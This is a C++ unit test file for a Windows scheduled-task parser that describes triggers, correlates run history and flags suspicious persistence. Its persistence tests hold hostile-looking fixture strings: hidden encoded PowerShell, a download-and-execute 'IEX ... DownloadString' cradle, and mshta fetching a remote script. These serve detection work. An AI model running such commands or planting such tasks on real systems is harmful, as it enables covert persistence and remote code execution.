// SPDX-License-Identifier: GPL-3.0-or-later
#include "core/task_parse.hpp"

#include <cstdio>

using namespace ring0::tasks;

static int failures = 0;

#define CHECK(cond)                                                       \
    do {                                                                  \
        if (!(cond)) {                                                    \
            std::fprintf(stderr, "%s:%d: CHECK(%s)\n", __FILE__, __LINE__, #cond); \
            ++failures;                                                   \
        }                                                                 \
    } while (0)

static bool has(const std::vector<Finding>& f, std::wstring_view needle, int level = -1) {
    for (const auto& x : f)
        if (x.text.find(needle) != std::wstring::npos && (level < 0 || x.level == level)) return true;
    return false;
}

static HistEvent ev(std::uint32_t id, std::int64_t t, std::wstring task, std::wstring inst,
                    std::optional<std::uint32_t> result = std::nullopt, std::uint32_t pid = 0) {
    HistEvent e;
    e.id = id;
    e.t_ms = t;
    e.task = std::move(task);
    e.instance = std::move(inst);
    e.result = result;
    e.pid = pid;
    return e;
}

static void test_results() {
    CHECK(result_text(0, L"") == L"success");
    CHECK(result_text(0x00041301, L"") == L"task is running");
    CHECK(result_text(0x8004131F, L"whatever") == L"an instance is already running");
    // The table beats FormatMessage for small exit codes.
    CHECK(result_text(1, L"Incorrect function.\r\n") == L"exit code 1 (generic failure)");
    // System text is trimmed and lowercased at the front.
    CHECK(result_text(0x80070002, L"The system cannot find the file specified.\r\n")
          == L"the system cannot find the file specified");
    CHECK(result_text(0xDEADBEEF, L"") == L"0xDEADBEEF");
    CHECK(result_text(42, L"") == L"exit code 42");
    CHECK(hex_code(0x41303) == L"0x00041303");
    CHECK(result_is_ok(0x00041303));
    CHECK(result_is_ok(0));
    CHECK(!result_is_ok(0x80070005));
}

static void test_durations() {
    CHECK(parse_iso_duration(L"PT5M") == 300);
    CHECK(parse_iso_duration(L"PT1H30M") == 5400);
    CHECK(parse_iso_duration(L"P1D") == 86400);
    CHECK(parse_iso_duration(L"P1DT2H") == 93600);
    CHECK(parse_iso_duration(L"PT0S") == 0);
    CHECK(!parse_iso_duration(L""));
    CHECK(!parse_iso_duration(L"5M"));
    CHECK(!parse_iso_duration(L"PT5"));
    CHECK(short_duration(300) == L"5m");
    CHECK(short_duration(3600) == L"1h");
    CHECK(short_duration(90) == L"1m 30s");
}

static void test_triggers() {
    TriggerSpec t;
    t.kind = TriggerKind::Daily;
    t.start = L"2026-12-14T03:00:00";
    CHECK(describe_trigger(t) == L"daily at 03:00");
    t.days_interval = 3;
    CHECK(describe_trigger(t) == L"every 3 days at 03:00");

    TriggerSpec w;
    w.kind = TriggerKind::Weekly;
    w.start = L"2026-12-14T09:30:00-05:00";
    w.days_of_week = 0b0001010;  // mon, wed
    CHECK(describe_trigger(w) == L"weekly on mon, wed at 09:30");
    w.days_of_week = 0x3E;
    w.weeks_interval = 2;
    CHECK(describe_trigger(w) == L"every 2 weeks on weekdays at 09:30");

    TriggerSpec once;
    once.kind = TriggerKind::Time;
    once.start = L"2026-12-24T18:15:00";
    CHECK(describe_trigger(once) == L"once at 2026-12-24 18:15");

    TriggerSpec boot;
    boot.kind = TriggerKind::Boot;
    boot.delay = L"PT5M";
    CHECK(describe_trigger(boot) == L"at boot, 5m delay");

    TriggerSpec logon;
    logon.kind = TriggerKind::Logon;
    CHECK(describe_trigger(logon) == L"at logon of any user");
    logon.user = L"HOST\\bob";
    logon.enabled = false;
    CHECK(describe_trigger(logon) == L"at logon of HOST\\bob (disabled)");

    TriggerSpec rep;
    rep.kind = TriggerKind::Daily;
    rep.start = L"2026-01-01T00:00:00";
    rep.repetition = L"PT1H";
    rep.repetition_span = L"P1D";
    CHECK(describe_trigger(rep) == L"daily at 00:00, repeat every 1h for 1d");

    TriggerSpec sess;
    sess.kind = TriggerKind::Session;
    sess.session_change = 8;
    CHECK(describe_trigger(sess) == L"on session unlock");

    CHECK(trigger_lane(TriggerKind::Weekly) == L"time");
    CHECK(trigger_lane(TriggerKind::Logon) == L"logon");
}

static void test_persistence() {
    // In-box task, signed system binary: nothing to say.
    TaskFacts ms;
    ms.path = L"\\Microsoft\\Windows\\Defrag\\ScheduledDefrag";
    ms.author = L"$(@%SystemRoot%\\system32\\defragsvc.dll,-801)";
    ms.system_principal = true;
    ms.actions.push_back({false, L"C:\\Windows\\System32\\defrag.exe", L"-c -h -o", true, false, L"", Signature::Signed});
    CHECK(is_builtin(ms.path, ms.author));
    CHECK(persistence_findings(ms).empty());

    // In-box rundll32 is noted but kept low.
    TaskFacts msr = ms;
    msr.actions[0].path = L"C:\\Windows\\System32\\rundll32.exe";
    CHECK(has(persistence_findings(msr), L"rundll32.exe", 1));

    // The classic: hidden, SYSTEM, third-party author, encoded powershell.
    TaskFacts bad;
    bad.path = L"\\Updater";
    bad.author = L"Contoso";
    bad.hidden = true;
    bad.system_principal = true;
    bad.actions.push_back({false, L"C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
                           L"-NoP -W Hidden -enc SQBFAFgA", true, false, L"", Signature::Signed});
    auto f = persistence_findings(bad);
    CHECK(has(f, L"encoded or obfuscated powershell (-enc)", 4));
    CHECK(has(f, L"hidden task", 2));
    CHECK(has(f, L"runs as system, authored by Contoso", 2));
    CHECK(!f.empty() && f.front().level == 4);  // sorted worst first

    CHECK(obfuscated_powershell(L"powershell.exe", L"-e AAAA") == L"-e");
    CHECK(obfuscated_powershell(L"pwsh.exe", L"-EncodedCommand AAAA") == L"-encodedcommand");
    CHECK(obfuscated_powershell(L"cmd.exe", L"/c powershell -c \"IEX (New-Object Net.WebClient).DownloadString('http://x')\"")
          == L"DownloadString");
    CHECK(obfuscated_powershell(L"powershell.exe", L"-c iex $x") == L"IEX");
    CHECK(obfuscated_powershell(L"powershell.exe", L"-ExecutionPolicy Bypass -File C:\\s.ps1").empty());
    CHECK(obfuscated_powershell(L"notepad.exe", L"-e foo").empty());
    CHECK(obfuscated_powershell(L"x.exe", L"[Convert]::FromBase64String('AA')") == L"FromBase64String");

    // Unsigned binary in a user profile.
    TaskFacts user;
    user.path = L"\\OneDrive Thing";
    user.author = L"HOST\\bob";
    user.actions.push_back({false, L"C:\\Users\\bob\\AppData\\Local\\x\\x.exe", L"", true, true,
                            L"c:\\users\\bob", Signature::Unsigned});
    f = persistence_findings(user);
    CHECK(has(f, L"action binary is unsigned (x.exe)", 3));
    CHECK(has(f, L"user-writable folder (c:\\users\\bob)", 3));
    CHECK(!has(f, L"hidden"));
    // A signed per-user install (PowerToys and friends) is only a note.
    user.actions[0].signature = Signature::Signed;
    f = persistence_findings(user);
    CHECK(f.size() == 1 && has(f, L"user-writable folder", 1));

    TaskFacts noauth;
    noauth.path = L"\\MicrosoftEdgeUpdateTaskMachineCore";
    noauth.system_principal = true;
    CHECK(has(persistence_findings(noauth), L"runs as system with no author", 1));

    // Missing binary suppresses the signature and path checks for that action.
    TaskFacts gone;
    gone.path = L"\\Leftover";
    gone.actions.push_back({false, L"C:\\Program Files\\Old\\old.exe", L"", false, false, L"", Signature::Unknown});
    f = persistence_findings(gone);
    CHECK(f.size() == 1 && has(f, L"action binary is missing", 2));

    // LOLBin in a third-party task is serious; COM handlers are not LOLBin checked.
    TaskFacts lol;
    lol.path = L"\\Sync";
    lol.author = L"Someone";
    lol.actions.push_back({false, L"C:\\Windows\\System32\\mshta.exe", L"http://x/a.hta", true, false, L"", Signature::Signed});
    lol.actions.push_back({true, L"C:\\Windows\\System32\\rundll32.exe", L"", true, false, L"", Signature::Signed});
    f = persistence_findings(lol);
    CHECK(has(f, L"mshta.exe", 3));
    CHECK(!has(f, L"rundll32.exe"));
    CHECK(is_lolbin(L"C:\\Windows\\SysWOW64\\CertUtil.exe"));
    CHECK(!is_lolbin(L"C:\\Windows\\System32\\notepad.exe"));
}

static void test_runs() {
    const std::wstring a = L"\\Backup";
    const std::wstring b = L"\\Microsoft\\Windows\\Defrag\\ScheduledDefrag";
    std::vector<HistEvent> evs = {
        // run 1 of a: time trigger, process 4242, success
        ev(107, 1000, a, L"{AAAA}"),
        ev(100, 1010, a, L"{AAAA}"),
        ev(129, 1050, a, L"", std::nullopt, 4242),
        ev(200, 1060, a, L"{AAAA}"),
        ev(201, 61000, a, L"{AAAA}", 0u),
        ev(102, 61010, a, L"{AAAA}"),
        // run of b overlapping: launched by user, action failed with a code
        ev(110, 2000, b, L"{BBBB}"),
        ev(100, 2001, b, L"{BBBB}"),
        ev(201, 5000, b, L"{bbbb}", 0x80070002u),  // instance case differs: still the same run
        ev(102, 5001, b, L"{BBBB}"),
        // run 2 of a: still running, its 129 arrives before 100 does
        ev(129, 99990, a, L"", std::nullopt, 777),
        ev(100, 100000, a, L"{CCCC}"),
        // terminated run
        ev(100, 200000, a, L"{DDDD}"),
        ev(111, 230000, a, L"{DDDD}"),
        // start failure with no instance
        ev(101, 300000, a, L"", 0x8004131Fu),
        // 129 that matches nothing
        ev(129, 900000, a, L"", std::nullopt, 1),
    };
    auto runs = correlate_runs(evs);
    CHECK(runs.size() == 5);
    if (runs.size() != 5) return;

    CHECK(runs[0].task == a && runs[0].start_ms == 1000 && runs[0].end_ms == 61010);
    CHECK(runs[0].state == RunState::Succeeded && runs[0].pid == 4242);
    CHECK(runs[0].trigger == L"time" && runs[0].result == 0u);

    CHECK(runs[1].task == b && runs[1].state == RunState::Failed);
    CHECK(runs[1].result == 0x80070002u && runs[1].trigger == L"user");
    CHECK(runs[1].end_ms == 5001 && runs[1].pid == 0);

    CHECK(runs[2].instance == L"{CCCC}" && runs[2].state == RunState::Running);
    CHECK(runs[2].end_ms == 0 && runs[2].pid == 777);

    CHECK(runs[3].state == RunState::Terminated && runs[3].end_ms == 230000);
    CHECK(runs[4].state == RunState::Failed && runs[4].result == 0x8004131Fu && runs[4].instance.empty());

    CHECK(run_state_name(RunState::Succeeded) == L"ok");
}

int main() {
    test_results();
    test_durations();
    test_triggers();
    test_persistence();
    test_runs();
    if (failures == 0) std::puts("task_parse: ok");
    return failures == 0 ? 0 : 1;
}
